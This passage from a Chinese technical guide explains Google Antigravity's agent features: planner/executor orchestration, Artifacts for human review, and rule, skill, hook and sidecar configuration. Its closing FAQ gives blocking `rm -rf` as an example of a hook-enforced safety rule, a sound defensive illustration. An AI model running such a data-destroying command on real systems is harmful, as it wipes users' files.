| **Gemini Neon** | 付费套餐默认主力，复杂规划与架构主力 | 512K | `Low` / `Medium` / `High`(默认) / `Extra`(`xhigh`) | Orchestrator 默认 **Planner**（也可选作 Executor） |
| **Gemini Carbon** | 高阶深度推理、跨库迁移与疑难排障 | 多档支持 | `Low` / `Medium` / `High` | Orchestrator 可选 **Planner** |
| **Gemini Argon** | Enterprise 专属企业级旗舰（GCP/Platform API） | 企业目录 | `Low` / `Medium` / `High` | 企业环境 **Planner** |
| **Gemini Helium** | 全套餐可用的高速高能效执行主力 | 512K | `Low` / `Medium` / `High`(默认) / `Extra`(`xhigh`) | Orchestrator 默认 **Executor** |
| **Gemini Hydrogen** | 全套餐可用的快速模型（Helium 不可用时兜底） | 全套餐 | 含 `Extra` | Executor 兜底 / 日常轻量编码 |
| **Claude Opus 5.5 (thinking)** | 合作伙伴旗舰推理模型（付费非试用/企业） | 伙伴档 | thinking | 可选独立模型或 **Planner** |
| **Claude Sonnet 5.5 (thinking)** | 合作伙伴均衡执行模型（付费非试用/企业） | 伙伴档 | thinking | 可选独立模型或 **Executor** |

另外，文档还提到了两个容易被忽略但很有意思的工程细节：
1. **CLI 思考档参数**：在 `agy` 中，`Extra` 档位对应 `xhigh`（例如 `--model gemini-4-neon-xhigh` 或 `--model gemini-helium-xhigh`）。但在选中 Orchestrator 时，因为 Planner 与 Executor 各有独立档位，独立的 `/effort` 命令不会生效，而是直接在 `/model` 菜单里分别调节两侧角色与思考深度。
2. **专用非可配辅助模型**：例如生成 UI mockup、页面配图与架构图时，工具链会调用 **Nano Banana 2**，不需要用户手动切换主模型。

---

## 三、深入拆解 Orchestrator 的四大协作合同

为什么 Orchestrator 在同一个 Turn 内就能无缝配合？它的核心不是魔法，而是四条非常清晰的**状态机移交规则**：

### 合同 1：Planner 先行，纯问答零交接
当请求进来时，**Planner（默认 Gemini Neon）** 先以只读模式探索代码库、查清依赖边界，并产出一份带 **`replan_if`（重规划触发条件）** 的具体方案。
如果用户只是问“解释一下这个中间件为什么会死锁”或者“帮我做一次纯代码评审”，Planner 会直接回答完事，**根本不触发向 Executor 的交接**，避免画蛇添足。

### 合同 2：Executor 接手高频施工
一旦需要搜索、多文件编辑、运行构建与跑单测，控制权交给 **Executor（默认 Gemini Helium，不可用时回退 Gemini Hydrogen）**。它拿着明确的步骤和验收标准一路快跑，把原本耗费大量高阶配额的机械 I/O 操作全部吃掉。

### 合同 3：遇阻自动回交重规划（Automatic Re-planning on Friction）
这是 Orchestrator 和静态 Router 最根本的分水岭。只要满足以下任意一条摩擦信号，执行权**立刻交回 Planner**：
- 验证或测试**连续失败 2 次**（避免小模型死磕同一条报错）
- 某个接口行为、数据结构或依赖返回值**与预期不符**
- 碰到计划阶段未决的**设计分叉**

Planner 接手后不会从零瞎重来，而是带着已经完成的进度和最新报错证据修订计划，再把修正后的步骤发回 Executor。

### 合同 4：定期进度复核与中途插话
在较长任务中，或者用户在执行半途发来一条补充指令（Steering）时，Executor 会向 Planner 汇报当前状态，由 Planner 决定“继续执行、收尾总结，还是改道重规划”。

### 一个超干净的边界优化：同模型同档免交接
在 App `v2.36.0+` / CLI `v1.5.17+` 中，如果你把 Planner 和 Executor 都设成 **Gemini Neon**，但思考档不同（例如 `High` 规划 + `Low` 执行），交接照常发生；如果你把两边的模型**和思考档**设成完全一致，系统会自动跳过交接协议，直接按单模型运行，零额外开销！

---

## 四、用 JSON 视角看懂“规划 → 交接 → 回交”的数据契约

虽然官方不公开内部线上报文，但我们可以用等价的公开语义 JSON，直观理解双模型之间到底在传递什么结构化契约（第 10 章的 `mini_antigravity/orchestrator.py` 就是按这个结构实现的）：

```json
{
  "plan_version": 1,
  "planner_model": "gemini-4-neon (high)",
  "executor_model": "gemini-helium (high)",
  "goal": "Fix LAUNCH15 promo rounding bug and verify checkout total",
  "steps": [
    { "id": "S1", "action": "read_file", "target": "src/pricing.py" },
    { "id": "S2", "action": "write_file", "target": "src/pricing.py", "summary": "Round half-up to 2 decimals" },
    { "id": "S3", "action": "command", "target": "pytest tests/test_checkout.py" }
  ],
  "replan_if": [
    "Verification fails 2 consecutive times",
    "Policy or PreToolUse hook blocks a step",
    "Interface contract differs from assumptions"
  ]
}
```

当 `S3` 连续两次报错时，交接回去的不是一整锅混沌聊天记录，而是一条清晰的回交事件：`{ "step_id": "S3", "reason": "2 consecutive failures", "last_error": "Decimal vs float mismatch" }`。

---

## 五、CLI 启动实战与 BYOK 计费优先级

在终端里直接启用 Orchestrator 非常直观：

```bash
# 查看当前账号可用的所有模型标识符
agy models

# 交互式启动（配合 /model 面板用 ←/→ 分别选 Planner 与 Executor 及思考档）
agy --model gemini-pro-orchestrator

# 无头 CI/脚本模式直接调用
agy -p "Add input validation to the signup form and run the tests." \
    --model gemini-pro-orchestrator
```

此外，桌面 App `v2.38.0+` 面向个人 Google 账号开放了 **BYOK（Bring Your Own Gemini API Key）**：
- Key 保存在系统钥匙串（macOS/Windows 的 `antigravity.byok` 服务，或 Linux `0600` 权限的 `~/.config/antigravity/byok-secrets.json`）。
- **没有隐式回退（No Automatic Fallback）**：一旦启用个人 API Key，本地推理与 Commit Message 生成**总是**走你的 Key，即便 Key 超限或报错也不会偷偷扣你的套餐配额——避免账单错乱，这是非常严谨的工程决策。
- 云端 Remote Agents 和语音功能仍继续使用 Antigravity 套餐配额。

### 真实排障演练：看看一次“双模型救火”是怎么省下 60% 配额的

我们来走一个真实感十足的排障场景：假设你要把一个老旧 Python 服务的 HTTP 客户端从 `requests` 迁移到异步 `httpx`，涉及 14 个调用文件和对应的 mock 测试。

1. **第 1 步（Planner：Gemini Neon `High`）**：先只读扫完目录和 `pyproject.toml`，识别出其中 2 个文件在同步上下文里被外部回调调用、不能强行改成 `async def`，于是写下带边界条件的计划与 `replan_if`——“如果异步边界感染到对外公开接口，立刻停止并回交重新设计”。这一步只花了一轮高阶推理，就把最容易踩翻车的架构地雷提前排掉了。
2. **第 2～8 步（Executor：Gemini Helium `High`）**：拿着清晰清单高速推进，搜索导入语句、逐文件改写 `client.get` 为 `await client.get`、同步更新 `pytest` 异步标记、跑完整单测。这些机械而高频的编辑步骤对代码理解精度要求适中，快模型既稳又便宜，几秒钟就推进了大半。
3. **第 9 步（遇阻触发自动回交）**：测试突然在 `retry_middleware.py` 连续两次报错——因为 `httpx` 的连接超时异常层级和 `requests` 不一样，导致重试拦截器漏抓了异常。按照合同 3，Executor 绝不盲目乱改第三个补丁，而是打包失败摘要立刻交回 Planner。
4. **第 10 步（Planner 修订并收尾）**：Gemini Neon 只看了那一份报错和中间件片段，迅速定位出应统一捕获 `httpx.TimeoutException` 及其基类 `httpx.TransportError`，更新计划步骤后再次交回 Executor 执行并通过全量测试。

对比“全程单跑旗舰模型”，这个流程把 70% 以上的工具往返都卸给了高速执行模型；对比“全程单跑快模型”，它又在架构划分和异常层级陷阱这两个最致命的节点上有顶配大脑兜底。这就是工程界梦寐以求的“**帕累托最优折中**”。

---

## 六、公开文档锚点

- 模型矩阵、Orchestrator 设置与 BYOK 规则：[Choose a model](https://antigravity.google/docs/models)
- CLI 思考档位说明：[`/effort` command](https://antigravity.google/docs/cli/commands/effort)
- 五种模式选型对比：[Choosing an agent pattern](https://antigravity.google/docs/learn/choosing-an-agent-pattern)

---

## 七、常见问答（FAQ）

**Q1：什么时候应该用 Orchestrator，什么时候干脆单选 Gemini Neon 或 Gemini Helium？**
- **日常 80% 的功能开发、修 Bug、跨文件调试** → 选 **Orchestrator**。
- **每一步都需要极限深度推理**（从零设计分布式共识、追踪微妙竞态条件、跨仓库迁移）→ 单选 **Gemini Neon / Carbon**，避免来回交接切碎上下文。
- **边界极其清晰的快活**（升级依赖、删重、写模板代码、给纯函数补单测）→ 单选 **Gemini Helium / Hydrogen**，省掉规划步骤更快落地。

**Q2：如果我在任务跑到一半时手动切换了模型，会不会当场打断执行？**
不会。文档明确说明：运行中切换模型时，当前 Turn 会继续用原模型把当前步骤跑完，直到下一轮（或你手动取消）才切换到新模型。

**Q3：Orchestrator 是多智能体（Multi-Agent）吗？**
严格说是**单会话双模型协作**（只有一个对话主线和一个代理角色，只是 Turn 内切换模型）。如果你需要多个独立上下文的代理并行干活或彼此挑刺，请看第 6 章的 Subagents、`/run-workflow`、`/swarm` 与 `/boost`。

---

## 八、直接抄作业检查单

- [ ] 如果你的平台要省钱提速，**优先做 Turn 内 Planner/Executor 交接**，而不是只做入口一次性分类的 Prompt Router。
- [ ] 在计划数据结构里强制加上 **`replan_if` 显式触发器**，并将“连续验证失败 N 次（例如 2 次）”写死为回交红线。
- [ ] 允许纯问答和只读评审跳过交接，**别让双模型协作给简单问题增加无谓延迟**。
- [ ] 对 BYOK API Key 遵循“**显式失败、绝不静默回退扣套餐配额**”的透明计费契约。

---

# 第 3 章：Artifacts 透明协作层 —— 用“交付物与验收单”取代肉眼盯日志

> **一句话心智模型**：**当 Agent 能一口气工作 10 分钟甚至 1 小时时，人类最稀缺的不再是打字速度，而是“审阅带宽”——Artifacts 的本质，就是把零散的工具调用压缩成少数几个结构化里程碑交付物：施工前看 `implementation_plan.md`（阻断门），竣工后看 `walkthrough.md`（验收单）。**

---

## 一、日常类比：你想要“全程直播”，还是“设计图 + 竣工报告”？

假设你请一位装修队队长帮你改造厨房。如果队长每隔 30 秒就给你发一条微信：
- “我打开了橱柜门”
- “我拧下了一颗螺丝”
- “我发现扳手不太合手，换了一把”
- “我又量了一次水龙头尺寸”

你不到十分钟就会被轰炸到崩溃，干脆闭眼回一句“行行行你看着办吧”。**一旦人类放弃审阅，自主代理也就失去了最重要的安全网。**

真正专业的协作只有两个高杠杆节点：
1. **动工前**：队长递给你一张**施工蓝图**（打算拆哪面墙、买哪批管材、预算多少）。你在图上圈出“水槽再往左移 10 厘米”，签字说“开工”。
2. **完工后**：队长递给你一份**竣工验收报告**（改了什么、试水压有没有漏、附带前后对比照片）。你对着验收单打钩，如果哪一项证据不够，就在报告那一行写一句“再拍一下地漏排水测试”。

Google Antigravity 的 **Artifacts 体系**，就是把这套人类协作了几百年的工程默契，原生做进了 App、Mobile 和 CLI 三端 UI 里。

![Artifacts 透明协作层](assets/diagrams/04-artifacts-verification-ux.png)

---

## 二、五大核心 Artifact 类型全解析

对照公开文档 [Artifacts](https://antigravity.google/docs/artifacts)、[Implementation plan](https://antigravity.google/docs/implementation-plan) 与 [Walkthrough](https://antigravity.google/docs/walkthrough)，这套透明层包含五类核心交付物：

### 1. Task Checklist（实时任务清单）
把大目标拆成可追踪的状态项。每个步骤只有四种一目了然的状态：
- `[ ]` **Pending**：尚未开始
- `[/]` **In Progress**：正在执行
- `[x]` **Done**：已完成且经过验证
- `[!]` **Blocked**：被权限、Hook 或测试失败阻断，等待重规划或人工介入

### 2. Implementation Plan（实施计划 —— 阻断式审批门）
当你输入 `/plan` 或遇到高风险跨文件改动时，代理会先在**无副作用只读模式**下勘察仓库，如果需求模糊还会先向你发起结构化追问（想做更深的苏格拉底式需求拷问，还可以先跑 `/grill-me`）。随后落盘一份 `implementation_plan.md`，列出：
- 目标描述（Goal Description）
- 拟改动的文件与技术方案
- 内联代码 Diff 预览（Proposed Diff）
- 验证计划（Verification Plan）

**关键契约：不管你把 Artifact 审阅策略调成什么样，`implementation_plan.md` 都是一个显式的“施工前确认门禁”**——卡片上带着蓝色的 **Proceed** 按钮，你点头之前不会偷偷改本地源码。

### 3. Review Changes（统一代码 Diff）
聚合本次任务修改的全部文件（例如 `3 files changed +38 -0`），提供语法高亮的统一 Diff 视图：
- 桌面端和 IDE 内支持**逐行 Accept / Reject**，以及在某一行挂接评审评论。
- 手机端也原生支持滑动浏览统一 Diff，并能 **Quote** 某段内容直接回传到下一条提示里。

### 4. Walkthrough（竣工验收单 —— 非阻断式报告）
**它和 Implementation Plan 最重要的区别在于：Walkthrough 不阻断执行流！** 卡片上没有 `Proceed` 按钮，CLI `/artifact` 选择器也不要求你点批准或拒绝。它通常包含四块清晰内容：
- **Summary**：哪怕是不写代码的产品经理或设计师也能看懂的成果摘要
- **Changes Made**：按文件或功能模块分组的变更清单（附可点击的文件与行号链接）
- **What Was Tested**：实际验证过的用例、边界条件与浏览器流程
- **Validation Results**：原汁原味的测试命令与通过/失败输出（如 `tests 5 | pass 5 | fail 0`），避免模型“脑补测试通过”。

### 5. Media & Interactive HTML（富媒体与交互件）
- **截图与浏览器录屏**：内嵌进 `walkthrough.md`，桌面端支持流式回放最高 **200 MB** 的音视频与录屏文件。
- **PDF 与 Mermaid**：桌面端可直接把渲染后的 Markdown 交付物 **Export as PDF**；CLI 在支持 Kitty 图形协议的终端（如 Kitty、Ghostty）里能把 Mermaid 直接画成图。
- **交互式 HTML（`/generative_ui`）**：针对当前任务临时生成的小工具、计算器或可交互看板，支持页内搜索（`Cmd/Ctrl+F`）和划词 **Comment / Add to Chat**。

---

## 三、人机异步协作的秘密武器：行内批注（Inline Comments）

为什么很多 AI 工具的“确认计划”不好用？因为只给了“同意”和“拒绝”两个死按钮——你想微调一个小细节，得自己在聊天框重新写一大段“把计划里第三节第 2 条那个 404 返回体改成和 DELETE 一样”。

Antigravity 把文档评审搬进了 Artifact 面板：
1. 在 `implementation_plan.md` 或 `walkthrough.md` 里**高亮选中任意句子或段落**。
2. 点击 **Comment**（或按 `c`）写下具体意见，比如：“*404 返回体复用 DELETE 的结构，别让客户端处理两套 schema*”。
3. 多条评论不会立刻打断正在思考的界面，而是打包成一个 **`2 Comments` 标签（Chip）** 悬停在输入框上方，鼠标放上去就能预览每一条对应哪一行。
4. 你可以继续点 **Proceed**（带着这 2 条批注直接按修订意见开工），也可以先发消息让它改完计划再审第二版。

对 **Walkthrough** 追要证据也是同理：如果觉得“没测过期 API Key 返回 401”，直接在 `Validation Results` 那块划词批注：“*补一个过期 Key 返回 401 的测试，把更新后的 `npm test` 输出贴进来*”。Agent 会补测并**原地更新同一份 `walkthrough.md`**，不会生出一堆 `walkthrough_v2.md` 垃圾文件。

---

## 四、进阶技巧：用一条 Workspace Rule 固化你的团队验收标准

如果你的团队每次 PR 都要求固定的验收证据，根本不需要每回手动打字提醒！直接参照官方文档，在 `.agents/rules/walkthrough-evidence.md` 放一条 `model_decision` 规则：

```markdown
---
trigger: model_decision
description: "Apply whenever creating or updating a walkthrough artifact after completing a task."
---

# Walkthrough verification evidence

Whenever you create or update a walkthrough, include:

- The exact test, lint, and build commands you ran along with their pass/fail summary.
- At least one edge-case check covering invalid input or an empty state.
- Desktop and 390px mobile screenshots embedded directly in the walkthrough for any UI change.
- A plain-language summary at the top for reviewers who aren't reading the code diff.
```

看这里的设计美感：**Artifact（协作载体）+ Rule（`model_decision` 按需触发的质量规范）** 双剑合璧——平时不占多余的规则预算，一旦代理准备写竣工报告，这条验收标准就会自动生效。

---

## 五、三端体验速览

| 产品表层 | 如何打开与交互 Artifacts |
| --- | --- |
| **Antigravity App** | 右侧 Overview 面板集中管理 Plans / Diff / PDF / 200 MB 流式视频 / 交互 HTML，支持 `Export as PDF` 与 `Refresh` |
| **Antigravity Mobile** | 原生渲染 Markdown、LaTeX、Jetpack PDF/PDFKit、可缩放图片与 Diff；折叠屏/iPad 双栏对照，支持行内评论与 `Quote` |
| **Antigravity CLI** | `/artifacts`（或 `Ctrl+R`）进入键盘面板，`t` 打开标题大纲，自动折叠 carousel，支持 Kitty/Ghostty 渲染 Mermaid |

### 为什么“可编辑批注的计划”能把返工率压低一个数量级？

很多工程师一开始会低估 Artifacts 的威力，觉得“不就是把回复存成 Markdown 文件吗”。其实它背后藏着三个极精妙的心理学与工程学设计：

- **第一，消灭“模糊同意”**：聊天记录里模型说“接下来我会重构这三个模块并更新测试”，你很难立刻发现它漏掉了向后兼容分支。而 `implementation_plan.md` 强制它把**目标、拟改文件清单、核心 Diff 预览与验证计划**并排摊开，任何一个遗漏在结构化列表面前都会立刻刺眼。
- **第二，降低“纠偏成本”**：如果用户只有“打回重来”一个选项，很多人为了省事干脆忍了瑕疵先让它跑完再自己手动修。行内划词评论（Inline Comments）让纠偏变得像在 Google Docs 里批注同事文档一样顺手：你只需精准圈出那一句话写下“这里复用旧的 404 错误结构”，其他已经想对的 90% 方案丝毫不受干扰。
- **第三，构建“审计与信任的证据链”**：对于不直接读 Diff 的协作角色（比如产品经理、设计师、财务或安全合规同事），`walkthrough.md` 是一份天然友好的交付件。它把“口头宣称修好了”强行升级为“截图 + 录屏 + 真实命令与原始 `pass/fail` 输出”，而且以后复盘“当时为什么要这么改、到底测过哪几种边界”时，翻开这份交付物就一目了然。

记住一句话：**聊天流适合探索灵感，Artifacts 才适合承载严肃的工程承诺与验收证据。** 凡是需要超过五次工具调用的任务，一旦脱离结构化交付物，人机之间的信任就会迅速崩塌。

---

## 六、公开文档锚点

- Artifacts 总览与三端查看器：[Artifacts](https://antigravity.google/docs/artifacts)
- 实施计划与行内批注：[Implementation plan](https://antigravity.google/docs/implementation-plan)
- 竣工验收报告与证据规范：[Walkthrough](https://antigravity.google/docs/walkthrough)
- 结构化规划命令：[Plan (`/plan`)](https://antigravity.google/docs/plan)

---

## 七、常见问答（FAQ）

**Q1：如果我只想快速改一行 typo，也会弹出 Implementation Plan 卡住我吗？**
不会。标准小任务直接执行；`Implementation Plan` 主要在 **Planning mode** 或显式敲 `/plan` 时触发。你也可以根据团队习惯调整项目级的 Artifact Review Policy。

**Q2：Walkthrough 会不会越来越臃肿？追测时会新建第二个文件吗？**
不会。官方文档约定：在同一会话的后续追改与补测中，代理会**原地更新既有 `walkthrough.md`**，保持唯一可信的验收入口。

**Q3：非工程师（产品/设计/测试）怎么看 Walkthrough？**
按“三步阅读法”：先看顶部 Summary 确认方向没偏 → 再看内嵌截图/录屏核对视觉与文案 → 最后扫一眼 Validation Results 的 `pass/fail` 数字。有疑问直接用大白话划词评论即可。

---

## 八、直接抄作业检查单

- [ ] 把代理输出区分成两类状态：**阻断式审批物（Plan）** 与 **非阻断式验收物（Walkthrough）**，别把所有报告都变成弹窗。
- [ ] 为长任务设计可原地更新的唯一 `walkthrough.md`，并强制保留**真实命令与原始 pass/fail 输出**。
- [ ] 支持将多条**划词批注打包为 Chip** 随下一次放行一并送回，大幅降低人机对齐成本。
- [ ] 把团队的验收底线写成一条 `trigger: model_decision` 的规则，只在生成交付物时按需加载。

---

# 第 4 章：5 层定制发现与渐进披露 —— Rules / Skills / Plugins / Hooks / Sidecars 全拆解

> **一句话心智模型**：**定制系统的成败取决于两个工程问题：一是“放进目录的文件到底谁生效、同名听谁的”（5 层发现 + `realpath` 去重），二是“挂了 100 份规范怎么不把上下文窗口撑爆”（双独立 20K 预算池 + 渐进披露）。**

---

## 一、真实的翻车现场：规则越写越多，AI 反而越来越笨

几乎每个重度用过 AI 编程工具的团队，都会踩过这个经典的坑：

第一周，大家兴冲冲在仓库里建了一份 50 行 `AGENTS.md`，效果拔群。第三周，前端同学塞进 300 行 React 规范，后端同学塞进 400 行数据库迁移禁忌，安全同学又塞进 250 行密钥审查清单。到了第二个月，每次不管你只是改一个 README 错别字，还是问一行 CSS 居中的问题，系统都要先把这 20,000 字“圣经”全量塞进上下文。

结果就是三重灾难：
1. **注意力稀释**：模型被不相干的 SQL 规范分散注意力，反而忘了你眼前要求改的 CSS。
2. **配额与延迟双爆**：每轮对话白白烧掉几千上万输入 Token，响应慢如蜗牛。
3. **冲突变成玄学**：个人目录、公司共享配置、子项目 `.agents/` 里同时放了两个叫 `deploy` 的技能，加上软链接反复引用，没人知道到底加载了哪一份。

Antigravity 用一整套严密的**发现协议 + 预算隔离 + 渐进披露**机制，彻底根治了这些问题。

![5 层定制发现机制](assets/diagrams/05-customization-discovery.png)

---

## 二、5 层定制发现机制：向上回溯、优先级覆盖与去重

对照公开文档 [Customization discovery](https://antigravity.google/docs/customization-discovery)，Antigravity 从 **Workspace（项目级）** 与 **Personal（个人级）** 两大范围读取定制内容，并严格按下面的顺序扫描和裁决冲突：

### 1. 同名冲突 5 层优先级（1 最高 → 5 最低）

| 优先级 | 来源位置 | 说明 |
| --- | --- | --- |
| **1** | 仓库内个人目录 | 若仓库根 `.gemini/config.json` 配置了 `"personal_customization_dir": "people/{user}"`，优先读取 `people/<user>/.agents/` |
| **2** | Workspace 向上回溯链 | 从当前工作目录（`services/api/`）逐级向上扫至仓库根（`.git` 或 `.jj`），绝不越过仓库根，**也不向下钻子目录** |
| **3** | 个人全局配置 `~/.gemini/config/` | Windows 下为 `%USERPROFILE%\.gemini\config\`，在 App 与 CLI 之间通用 |
| **4** | 跨工具 `~/.agents/skills/` | 仅用于开放标准 Agent Skills；同名时 `~/.gemini/config/skills/` 胜出 |
| **5** | Built-in 内置目录 | 平台内置技能与代理（如 `agy-customizations`、`run-workflow`、`research`、`browser`） |

> **CLI 补充说明**：Antigravity CLI 还会读取 `~/.gemini/antigravity-cli/skills/` 与 `~/.gemini/skills/`（App 不读），且在 CLI 里它们的优先级高于上述 5 层，Manifest 的 `exclude` 也无法隐藏它们。

### 2. 三条最容易踩坑的硬规则

1. **只做一级扁平扫描**：`.agents/rules/security/api-keys.md` 和 `.agents/skills/database/migrate-schema/` 默认会被**直接跳过**！要加载嵌套项，要么挪上一层，要么写进发现清单 JSON。
2. **Rules 累加，Skills / Agents 单胜出**：发现的所有 Rules 会合并在一起生效；而同名的 Skills 或 Custom Agents 只保留优先级最高的那一份。插件内的技能自动带 `<plugin>:<skill>` 命名空间，天然免冲突。
3. **Realpath 归一化去重**：解析符号链接后的真实绝对路径只计入一次，防止同一份规则或技能因为软链接被双倍加载和双倍扣预算。而且系统在**每一轮对话前自动热重读**（CLI 可手动 `/skills reload`）。

### 3. 用 Discovery Manifest 跨项目复用

对于不在标准目录、或嵌套更深的规则与技能，可以放在 `.agents/skills.json`（或 `rules.json` / `agents.json` / `plugins.json`）里显式挂载：

```json
{
  "inherits": [
    {
      "path": "/home/developer/team-config/.agents/skills.json",
      "include_only": ["fix-lint-errors"]
    }
  ],
  "entries": [
    {
      "path": "tools/agent-skills",
      "exclude": ["load-test"]
    },
    {
      "path": ".agents/skills",
      "include_only": ["database/migrate-schema"]
    }
  ]
}
```

注意：**Manifest 不支持通配符**（`load-*` 匹配不到 `load-test`），路径支持相对路径、绝对路径与 `~/` 家目录展开。

---

## 三、渐进披露与双独立 20,000-Token 预算池

解决“谁被发现”之后，下一个核心问题是“**怎么省 Token 又不丢能力**”。

![渐进披露与双 20K 预算池](assets/diagrams/06-progressive-disclosure.png)

Antigravity 把常驻预算拆成**两个互不挤占的 20,000-Token 预算池**：

- **预算池 A（Rules Budget · 20,000 tokens）**：只计算全局与当前激活的 `always_on` 规则。超出后，体积最大的规则会被**自动降级为轻量指针**（`- <path>: <description>`），模型需要时再去读文件。单文件（展开 `@[label](path)` 引用后）上限 **24,000 字节**。
- **预算池 B（Customization Budget · 20,000 tokens）**：由所有用户 Skills、Custom Subagents、Workflows、MCP 工具共享（内置技能不占此预算）。每个用户 Skill 默认只计入 `name + path + description`；超出时先驱逐体积最大的条目（仅剩名称，去掉描述）。

### Rules 的四种 `trigger` 模式

独立文件 `AGENTS.md` 和 `GEMINI.md` 无需 Frontmatter，默认 `always_on`；而放在 `.agents/rules/*.md` 里的模块化规则**必须**在顶部声明合法的 YAML Frontmatter：

```markdown
---
trigger: model_decision
description: "Apply these guidelines whenever writing or reviewing database migrations or SQL schema changes."
---

# Database Migration Rules
1. Never drop or rename a column in a single deployment; use expand-and-contract.
2. Always add `CONCURRENTLY` when creating indexes on existing PostgreSQL tables.
```

四种合法触发值：
- `always_on`：每轮全量注入（慎用，只放全仓铁律）
- `model_decision`：平时只挂路径和 `description`，任务匹配时模型才读全文（**最推荐用于领域长文档**）
- `glob`：只有操作匹配 `globs: "*.proto, **/*.pb.go"` 的文件时才激活
- `manual`：仅在显式 `@` 提及时加载（适合发版检查单，App 支持）

> **静默丢弃陷阱**：`.agents/rules/*.md` 如果漏写 Frontmatter，或者把 `always_on` 误写成驼峰 `alwaysOn`，系统会**静默丢弃**该规则，不报错！写完记得用 App 的 `Settings > Projects > Customizations` 或 CLI 的 `/skills` 检查到底加载了没。

### Skills 的三阶段渐进披露与 Negative Triggers

Skills 遵循开放的 [Agent Skills](https://agentskills.io/home) 标准，生命周期严格分为三步：
1. **Discovery（发现）**：每轮只向模型展示 `name` + `description` + 路径。
2. **Activation（激活）**：任务相关或用户敲 `/<skill-name>` 时，才按需读取 `SKILL.md` 正文（单次文件读取上限 **800 行 / 45 KiB**；预加载模式正文截断上限 **24,000 字节**）。
3. **Execution（执行）**：大篇幅参考表挪进 `references/`，可重复脚本放进 `scripts/`（提示模型先跑 `--help` 当黑盒调用，别把整份源码读进上下文）。

**高手都在用的防误触发技巧——写 Negative Triggers**：

```yaml
---
name: database-migrations
description: >-
  Creates, validates, and applies PostgreSQL schema migrations using Prisma.
  Use when adding tables, altering columns, or writing migration scripts.
  Don't use for ad-hoc read queries, seed data, or ORM query debugging
  (use the database-query skill instead).
---
```

当技能库涨到三五十个时，一句简短的 `"Don't use for..."` 就能大幅降低语义路由误激活！

---

## 四、五大定制原语横向对比：Rules / Skills / Plugins / Hooks / Sidecars

除了 Rules 和 Skills，Antigravity 还提供了 Plugins、Hooks 与 Sidecars 三种原语。一张图看懂它们的分工：

![五大定制原语对比矩阵](assets/diagrams/07-five-customization-types.png)

### 1. Hooks（确定性生命周期拦截器）
规则只能“劝”模型遵守；**Hooks 则是 100% 硬执行的 Shell 脚本安检门**。它支持六大事件：`SessionStart`、`PreToolUse`、`PostToolUse`、`PreInvocation`、`PostInvocation`、`Stop`，并用正则 `matcher` 精确绑定真实工具名（如 `read_file`、`write_file`、`run_command`、`call_mcp_tool|mcp_.*`、`browser_.*`）。

```json
{
  "my-linter-hook": {
    "PostToolUse": [
      {
        "matcher": "run_command",
        "hooks": [
          { "type": "command", "command": "./scripts/lint.sh", "timeout": 10 }
        ]
      }
    ]
  },
  "safety-gate": {
    "PreToolUse": [
      {
        "matcher": "run_command",
        "hooks": [
          { "command": "./scripts/safety-check.sh" }
        ]
      }
    ]
  }
}
```

### 2. Sidecars（后台常驻进程与定时 Automations）
仅在 **Antigravity App**（全局 `~/.gemini/config/sidecars/` 或全局插件内）运行，**不从仓库级 `.agents/plugins/` 运行**以防偷跑。它既可以守护自定义脚本，也能用内置 `schedule` + cron 表达式（支持 `CRON_TZ=America/Los_Angeles 0 9 * * 1`）定时通过 `agentapi new-conversation` 拉起无人值守代理：

```json
{
  "display_name": "Weekly PR check",
  "description": "Lists open pull requests with failing checks every Monday at 9:00 AM.",
  "builtin": "schedule",
  "args": [
    "CRON_TZ=America/Los_Angeles 0 9 * * 1",
    "agentapi",
    "new-conversation",
    "--",
    "In ${repo_dir}, list my open pull requests with failing checks."
  ]
}
```

如果 Sidecar 声明了 `agent_permissions` 或 `arguments`，启用前会强制弹出权限审查对话框，并在 `~/.gemini/antigravity/sidecar_data/<sidecarId>/` 下隔离存储 `data/`、`logs/` 和 `events/`。

### 3. Plugins（版本化分发打包箱）
把 **Skills + MCP Server + Custom Agents + Rules + Hooks + Sidecars** 打成一个带 `plugin.json` 的版本化目录，用 `agy plugin validate <path> --strict` 校验，一键发布到 Marketplace 或跨项目安装（App 与 CLI 自动同步）。

### 实战排错手册：定制文件“明明放了却没生效”？按这 5 步查

在日常使用和团队推广过程中，80% 的“我的规则/技能失灵了”都能用下面五步在 30 秒内定位：

1. **查扫描深度**：是不是不小心建成了 `.agents/rules/backend/sql.md` 或 `.agents/skills/db/migrate/SKILL.md`？默认扫描只有**一层深度**，要么上移一级，要么登记到 `rules.json` / `skills.json` 的 `include_only` 字段里。
2. **查 Frontmatter 合法性**：`.agents/rules/*.md` 是否漏了顶部 `---`？是不是手误写成了驼峰 `alwaysOn` / `modelDecision`？只要不是四个精确枚举值（`always_on`、`model_decision`、`glob`、`manual`），规则会被**静默丢弃**。
3. **查所在目录层级**：是不是把 `AGENTS.md` 放在了工作区**下方**的子目录（比如打开仓库根，却把规则写在 `src/api/AGENTS.md`）？向上回溯链只往父目录走，绝不向下钻。
4. **查信任状态与预算溢出**：Hooks、MCP、Custom Agents 和可执行插件在**未信任仓库**里会被 Restricted Mode 拦截；而如果 `always_on` 规则塞太满超过了 20,000-Token 预算池，大文件会自动降级成轻量指针，别误以为“没加载”，去 App 的 `Settings > Projects > Customizations`（或 CLI `/skills`）里一眼就能看到当前实际生效的清单与 Token 占比。
5. **查同名覆盖与 App/CLI 差异**：如果你在 CLI 里把技能放进了 `~/.gemini/skills/`，桌面 App 是不会读这个目录的；想两端通用，务必统一放在 `~/.gemini/config/skills/`。另外别忘了 Manifest 里不支持 `load-*` 这种通配符，必须写完整名称或相对路径。

把这套五步排查清单贴在团队 Wiki 上，能省下无数次“是不是模型变笨了”的无效争吵。

---

## 五、公开文档锚点

- 5 层发现与 Manifest 语法：[Customization discovery](https://antigravity.google/docs/customization-discovery)
- Rules 触发模式与预算限制：[Rules](https://antigravity.google/docs/rules)
- Skills 开放标准与渐进披露：[Agent skills](https://antigravity.google/docs/skills)
- 插件体系与打包分发：[Plugins](https://antigravity.google/docs/plugins)
- 生命周期钩子与事件格式：[Hooks](https://antigravity.google/docs/hooks)
- 后台进程与定时自动化：[Sidecars](https://antigravity.google/docs/sidecars)
- 上下文与 Token 工程入门：[Context and tokens](https://antigravity.google/docs/learn/context-and-tokens)

---

## 六、常见问答（FAQ）

**Q1：什么时候该写 Rule，什么时候该写 Skill，什么时候必须上 Hook？**
- **不变的约束和禁忌**（“禁止直接导入 `internal/`”）→ **Rule**
- **可复用的多步工作流**（“如何执行数据库零停机迁移”）→ **Skill**
- **绝对不能靠模型自觉的安全/格式底线**（“拦截 `rm -rf` / 写完必跑 `prettier`”）→ **Hook**

